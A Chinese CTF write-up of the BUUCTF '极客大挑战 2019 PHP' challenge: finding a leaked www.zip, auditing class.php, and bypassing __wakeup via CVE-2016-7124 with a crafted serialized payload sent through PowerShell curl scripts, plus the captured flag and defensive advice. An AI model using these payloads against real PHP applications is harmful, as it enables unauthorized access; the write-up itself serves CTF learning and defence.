---
title: "【web】 buuctf-PHP反序列化"
date: 2026-12-27 10:00:00
tags:
  - CTF
  - PHP反序列化
  - 源码泄露
  - CVE-2016-7124
categories: buuctf-CTF-web
---

# [极客大挑战 2019] PHP — Writeup

## 一、题目信息

| 项目 | 内容 |
|---|---|
| 题目来源 | BUUCTF / 极客大挑战 2019（本题打的是 CTF2 镜像） |
| 题目名称 | PHP |
| 分类 | Web |
| 难度 | 简单 |
| 考点 | 备份文件泄露 → PHP 反序列化 → `__wakeup` 绕过（CVE-2016-7124） |
| 靶机地址 | `https://xxxx.env.ctf2.wetolink.com/`（动态，每场不同） |
| 工具 | dirsearch + curl.exe（PowerShell）+ PHP 本地复现 |

## 二、考点判断

首页是一只 three.js 写的猫玩毛线球动画，页面上两句楷体小字：

```
因为每次猫猫都在我键盘上乱跳，所以我有一个良好的备份网站的习惯
不愧是我！！！
```

"备份习惯"→ **源码泄露**，典型路径就是备份压缩包被打包扔在 Web 根目录。不是页面上看出来的。三件套定性：dirsearch 扫出 `www.zip` → 审 `index.php`/`class.php` 找到 `unserialize($_GET['select'])` → 绕 `__wakeup`。

## 三、解题过程（实录）

### Step 1：dirsearch 扫目录，找到备份

页面文案说"有备份的习惯"，但备份文件名得靠扫。用 dirsearch 跑一遍：

```powershell
python dirsearch.py -u https://<靶机地址>/
```

扫出 `www.zip`（200），curl 下载：

```powershell
curl.exe -s -o www.zip 'https://<靶机地址>/www.zip'
```

解压 5 个文件：`index.php`、`class.php`、`flag.php`、`index.js`、`style.css`。

> 扫不出来/全是 429 时的备选：降低线程数换 `-t 5`、加 `-w` 常见备份字典；或者按经验手动试 `www.zip` / `www.tar.gz` / `www.rar` / `backup.zip` / `index.php.bak` / `index.php~`。这题 `www.zip` 是明牌，文案已经把"有备份"写在脸上了，扫只是确认文件名。

**第一坑：`flag.php` 里的 `Syc{dog_dog_dog_dog}` 是假 flag**，原题故意放的诱饵，提交必判错。真 flag 在服务器那份 `flag.php` 里，只有走通反序列化让它被 `echo` 出来。

### Step 2：审源码

`index.php` 的功能部分只有 4 行：

```php
<?php
include 'class.php';
$select = $_GET['select'];
$res = unserialize(@$select);   // ★ 任意串直接反序列化，@ 吞掉报错
?>
```

注意它嵌在页面第 36 行一个 `<div style="...bottom: 70%...">` 里，**这个位置后面有用**。

`class.php` 关键逻辑（完整带批注版见文末附录）：

```php
class Name{
    private $username = 'nonono';     // 私有属性 → 序列化时属性名带 \0Name\0 前缀
    private $password = 'yesyes';

    function __wakeup(){
        $this->username = 'guest';    // ★ 会把 username 强改成 guest，必须绕过
    }

    function __destruct(){
        if ($this->password != 100) { ... echo "NO!!!hacker!!!"; die(); }  // 弱比较 !=
        if ($this->username === 'admin') { global $flag; echo $flag; }     // 强比较 ===
        else { echo "hello my friend~~sorry i can't give you the flag!"; die(); }
    }
}
```

通关条件：析构时 `username === 'admin'` 且 `password == 100`。拦路虎只有一个 `__wakeup`。

### Step 3：构造 payload

本地起 PHP 按原题逻辑生成序列化串：

```php
<?php
class Name{ private $username = 'nonono'; private $password = 'yesyes'; }
$a = new Name("admin", 100);
echo urlencode(serialize($a));
```

得到基串 `O:4:"Name":2:{...}`，再做两处手工改：

1. **`O:4:"Name"` → `O:4:"Name"`**：类名 `Name` 的 `O` 是**大写字母 O**，打成数字 `0` 会让 `unserialize` 第 0 字节就失败，且 `error_reporting(0)` + `@` 让服务端一声不吭——这是本题最阴的手误坑。
2. **`:2:` → `:3:`**：CVE-2016-7124，属性个数声明大于真实值 → 跳过 `__wakeup`（写 3、4、5 均可）。
3. **`%00` 不能丢**：私有属性真名是 `\0Name\0username`（长度 1+4+1+8=14，即 `s:14`），从网页复制最常坏在这里（`%00` 变空格、变 `\0` 字面、被二次编码成 `%2500`）。
4. **密码给整数 `i:100`**：源码是 `!= 100` 弱比较，传 `i:100` 或 `s:3:"100"` 都能过，但**用户名必须字符串** `s:5:"admin"`（`===` 强比较）。

URL 编码后的最终 payload（PowerShell 单引号内原样发，`%` 不是特殊字符）：

![1798336725100](C:\Users\86133\AppData\Roaming\Typora\typora-user-images\1798336725100.png)

```text
原型：O:4:"Name":3:{s:14:"\0Name\0username";s:5:"admin";s:14:"\0Name\0password";i:100;}
片段含义：
"O:4:""Name""",对象，类名 Name，长 4
:3:,声明 3 个属性（真实只有 2 个 → 绕 __wakeup 的关键）
"s:14:""\0Name\0username""",属性名，私有属性，真名 = \0+Name+\0+username，共 14 字节
"s:5:""admin""","字符串 ""admin"""
"s:14:""\0Name\0password""",同上，私有属性 password
i:100,整数 100

select=O%3A4%3A%22Name%22%3A3%3A%7Bs%3A14%3A%22%00Name%00username%22%3Bs%3A5%3A%22admin%22%3Bs%3A14%3A%22%00Name%00password%22%3Bi%3A100%3B%7D
```

### Step 4：差分定位（三发对照）

发一发没结果时别瞎改 payload，先打对照组把故障定位到具体一层。实际使用的三发对照脚本：

```powershell
$h = 'https://<靶机地址>/'
function P($n,$p){ "select=O%3A4%3A%22Name%22%3A$n%3A%7Bs%3A14%3A%22%00Name%00username%22%3Bs%3A5%3A%22admin%22%3Bs%3A14%3A%22%00Name%00password%22%3Bi%3A$p%3B%7D" }
foreach($c in @(@(2,101),@(2,100),@(3,100))){
  "===== 属性数=$($c[0])  密码=$($c[1]) ====="
  $r = curl.exe -s ($h + '?' + (P $c[0] $c[1]))
  $r | Select-String -Pattern 'Syc\{|CTF2\{|NO!!!hacker|hello my friend'
}
```

实测结果：

| 用例 | 响应回显 | 字节数 | 结论 |
|---|---|---|---|
| 不带参数 | 正常页面 | 1753 | 基线 |
| `:2:` + `i:101` | `NO!!!hacker!!! You name is: guest You password is: 101` | 1825 | 串没坏、对象建了、析构跑了，`__wakeup` 正常执行 |
| `:2:` + `i:100` | `hello my friend~~sorry i can't give you the flag!` | — | 只差 username 被 wakeup 改成 guest，坐实绕过点 |
| `:3:` + `i:100` | **flag**（见下） | 1795 | 命中 |

字节数差也自洽：`1795 - 1753 = 42`，正好是 41 字符的 flag 加一个空格。

> 管道直读看漏了就落盘比字节再定位：`curl.exe -s -o resp_c3_100.html ($h + '?' + (P 3 100))`，`Get-ChildItem resp_*.html | Select-Object Name,Length`，和基线（不带参数访问，1753 字节）一比就知道服务端多吐了什么、吐在哪。

```powershell
curl.exe -s -o resp_base.html   $h
curl.exe -s -o resp_c2_101.html ($h + '?' + (P 2 101))
curl.exe -s -o resp_c3_100.html ($h + '?' + (P 3 100))
Get-ChildItem resp_*.html | Select-Object Name,Length

$t3 = Get-Content .\resp_c3_100.html -Raw
$t3.Substring($t3.IndexOf('bottom: 70%'), 300)   # 直接切出 flag 所在的 div
```

### Step 5：找 flag 在哪

**第二坑：flag 不在 `</html>` 之后，在页面中部。**

老版本 PHP（本镜像 `X-Powered-By: PHP/5.3.3`，补丁前）遇到 `:3:` 这种属性个数不匹配，`unserialize` 会抛 `Unexpected end of serialized data`，**解析了一半的对象当场被销毁**——`__destruct` 在 `index.php` 第 36 行 `unserialize()` 调用处立刻执行，flag 被 echo 进 `bottom: 70%` 那个 div，后面的 HTML 照常续上：

```powershell
$t3 = Get-Content .\resp_c3_100.html -Raw
$j = $t3.IndexOf('bottom: 70%')
$t3.Substring($j, 300)
```

```
bottom: 70%;left: 640px;font-family:KaiTi;">
    CTF2{e81720f3-2e27-4d1b-996e-3ce8a485acd2}    </div>
```

浏览器里肉眼看不到它：黑色 20px 楷体、无定位修饰、上面还压着猫的全屏 canvas。通法是 `Ctrl+U` 搜 `{`。

### 过关路线回顾

```
首页（猫玩毛线球，"备份习惯"明示源码泄露）
  │  dirsearch 扫目录 → www.zip → 5 个文件
  ▼
flag.php 的 Syc{dog_dog_dog_dog} 是假 flag（诱饵）
  │
  ▼
index.php: unserialize(@$_GET['select'])   ← 审源码审出来的唯一入口
  ▼
class.php Name::__destruct
  ├─ password != 100  → 弱比较，i:100 直接过
  ├─ username === 'admin' → 必须 s:5:"admin"
  └─ __wakeup 强改 guest → CVE-2016-7124，:2: 改 :3: 跳过
  ▼
flag（回显在页面中部 div，非 </html> 之后）
```

## 四、完整直通命令

```powershell
$h = 'https://<靶机地址>/'
curl.exe -s -o flag.html ($h + '?select=O%3A4%3A%22Name%22%3A3%3A%7Bs%3A14%3A%22%00Name%00username%22%3Bs%3A5%3A%22admin%22%3Bs%3A14%3A%22%00Name%00password%22%3Bi%3A100%3B%7D')
Select-String -Path .\flag.html -Pattern 'CTF2\{|flag\{|Syc\{'
```

PowerShell / cmd 注意事项：

- `Select-String` 是 PowerShell cmdlet，**cmd 里不存在**（用 `findstr /i "flag" flag.html` 替代）
- 不要用 `--data-urlencode`，它会把 `%00` 二次编码成 `%2500`，null 字节就废了
- 落盘再搜比管道直读稳，也方便做差分对比

## 五、踩坑记录

| 现象 | 原因 | 解决 |
|---|---|---|
| 'Select-String' 不是内部或外部命令 | 在 **cmd** 里跑了 PowerShell 的 cmdlet | cmd 用 `findstr`，或干脆开 PowerShell |
| 发了 payload 页面毫无变化 | `O` 打成了数字 `0`，`unserialize` 第 0 字节失败且 `@` + `error_reporting(0)` 吞了报错 | 肉眼核对第一位是大写字母 O；F12 → Network → Request URL 看真实发出的串 |
| 命令行过滤永远空 | flag 前缀是平台自己的 `CTF2{`，过滤词只写了 `flag\{|Syc\{` | 落盘后全文搜 `{`，或把平台前缀加进正则 |
| 按"看 `</html>` 之后"老经验死等 | 本题 `:3:` 触发半成品对象**当场析构**，输出落在页面中部 div | `Ctrl+U` 搜 `{` 一劳永逸 |
| 提交假 flag 被判错 | 备份里 `Syc{dog_dog_dog_dog}` 是原题诱饵 | 必须走通 `__destruct` 拿真值 |
| 从博客复制的 payload 失效 | `\0` 变空格/丢失，或被二次编码成 `%2500` | 用本地 PHP 自己 `urlencode(serialize($a))` 生成；`%22` 和 `"` 等价但 `%00` 不可替换 |
| 三发对照全无输出 | 平台 PHP ≥ 5.6.25 / 7.0.10 已修补 CVE-2016-7124，`:3:` 会让 unserialize 整体失败、对象不产生、析构不触发 | 先打 `:2:+i:101` 对照组确认"通路正常"；若前两发正常、`:3:` 空且无半成品析构，换原版镜像实例 |

## 六、知识点总结

### 1. PHP 序列化格式速查

```
O:4:"Name":2:{s:14:"\0Name\0username";s:5:"admin";s:14:"\0Name\0password";i:100;}
│ │   │    │    │              │          │
│ │   │    │    └ 属性名        └ 字符串值 └ 整数值
│ │   │    └ 属性个数（本题的攻击点）
│ │   └ 类名
│ └ 类名长度
└ 类型标识（O=object, s=string, i=int, a=array, b=bool, N=null, R=引用）
```

私有/受保护属性的属性名会被"膨胀"：

| 可见性 | 属性名实际形态 | 示例长度 |
|---|---|---|
| public | `username` | `s:8:"username"` |
| protected | `\0*\0username` | `s:11` |
| private | `\0类名\0username` | `s:14`（本题） |

`\0` 是真实 null 字节，URL 传输必须写成 `%00`。

### 2. CVE-2016-7124（`__wakeup` 绕过）

- 影响版本：**PHP 5 < 5.6.25，PHP 7 < 7.0.10**
- 原理：反序列化时，若序列化字符串中声明的**对象属性个数大于真实属性个数**，引擎会跳过 `__wakeup()` 执行
- 本题利用：`Name` 真实 2 个属性，声明成 3 个 → `__wakeup` 不跑 → `username` 保持 `admin`
- 本镜像 `X-Powered-By: PHP/5.3.3`，补丁前版本，漏洞成立
- **补丁后的行为**（写 WP 时容易讲错的点）：属性个数不匹配 → `unserialize()` 返回 `false` / 抛 `Error at offset`，**对象直接不产生、`__destruct` 也不触发**，页面干干净净——和"payload 坏了"症状相同，必须靠 `:2:+i:101` 对照组区分

### 3. 析构时机决定输出位置（本题的回显特殊性）

`__destruct` 的触发时机有两种：

| 反序列化结果 | 对象去向 | `__destruct` 触发点 | 输出落点 |
|---|---|---|---|
| 完整成功（`:2:`） | 存进 `$res`，脚本**结束**时统一回收 | 页面最末尾 | `</html>` 之后追加 |
| 半途失败（补丁前版本 `:3:`） | 半成品对象**当场销毁** | `unserialize()` 调用处（`index.php` 第 39 行） | 页面**中部**那个 div 里 |

通用排查动作：**对照组 + 落盘比字节数 + Ctrl+U 全文搜 `{`**，别迷信"flag 在页面底部"的老经验。

### 4. 弱比较 / 强比较的利用分工

- `$this->password != 100`（弱比较）：`100`、`"100"`、`true` 都能过，payload 写 `i:100` 最稳
- `$this->username === 'admin'`（强比较）：类型+值全等，必须是字符串 `"admin"`，`i:0` 之类弱比较绕法（老 PHP 中 `0 == "admin"` 为 true 但 `0 === "admin"` 为 false）在 `===` 下全废
- 排查思路：看到 `!=` 想弱类型绕过，看到 `===` 就必须精确构造

### 5. 防御视角

- 不要把用户输入直接喂给 `unserialize()`；需要传结构化数据时用 `json_encode`/`json_decode`
- 若必须反序列化，PHP 7+ 可用 `unserialize($data, ["allowed_classes" => false])` 白名单化
- 生产环境关闭备份文件（`www.zip`、`.bak`、`.swp`、`.git/`）的 Web 可达性，部署管线里加清理步骤
- `error_reporting(0)` 静默吞错只是掩护，不改变引擎行为；测试环境应开 `E_ALL` 自查

## 七、Flag

```
CTF2{e81720f3-2e27-4d1b-996e-3ce8a485acd2}
```

（本题为 CTF2 镜像实例，flag 前缀为平台自己的 `CTF2{`；BUUCTF 原版实例提交其自己的 flag 值）

---

## 附录 A：class.php 完整源码（附审计批注）

```php
<?php
include 'flag.php';          // ★ 服务器上真实 flag.php 在这里，备份里的 Syc{...} 是假值

error_reporting(0);          // ★ 吞掉所有报错，坏 payload 也一声不吭

class Name{
    private $username = 'nonono';   // ★ 私有 → \0Name\0username，s:14，%00 不能丢
    private $password = 'yesyes';

    public function __construct($username,$password){
        $this->username = $username;
        $this->password = $password;
    }

    function __wakeup(){
        $this->username = 'guest';  // ★★ 本题唯一拦路虎：CVE-2016-7124 用 :3: 跳过
    }

    function __destruct(){
        if ($this->password != 100) {        // ★ 弱比较：i:100 直接过
            echo "</br>NO!!!hacker!!!</br>";
            echo "You name is: ";
            echo $this->username;echo "</br>";
            echo "You password is: ";
            echo $this->password;echo "</br>";
            die();
        }
        if ($this->username === 'admin') {   // ★ 强比较：必须 s:5:"admin"
            global $flag;
            echo $flag;                      // ★★ 终点：flag 在这里被 echo
        }else{
            echo "</br>hello my friend~~</br>sorry i can't give you the flag!";
            die();
        }
    }
}
?>
```

审计三步定性：入口（`index.php` 的 `unserialize(@$_GET['select'])`）→ 目标（`__destruct` 的 `echo $flag` 条件）→ 障碍（`__wakeup` 强改 username）。整条攻击链就是在"入口 → 障碍 → 目标"之间找绕过。

## 附录 B：本地复现方法

不想在靶机上瞎试时，用备份源码本地搭一发对照（PHP 5.x 行为一致）：

```php
<?php
// runner.php — 与 index.php 等价的验证器，flag.php 里换成自己的标记串
$_GET['select'] = "O:4:\"Name\":3:{s:14:\"\0Name\0username\";s:5:\"admin\";s:14:\"\0Name\0password\";i:100;}";
include __DIR__ . '/index.php';
```

| 用例 | 预期输出 |
|---|---|
| `:2:` + `i:101` | `NO!!!hacker!!! You name is: guest`（wakeup 生效的证据） |
| `:2:` + `i:100` | `hello my friend~~sorry i can't give you the flag!` |
| `:3:` + `i:100` | flag（输出在 `bottom: 70%` 的 div 位置） |

本地复现可以确认 payload 本身正确性，把"靶机问题"和"串的问题"彻底分开。
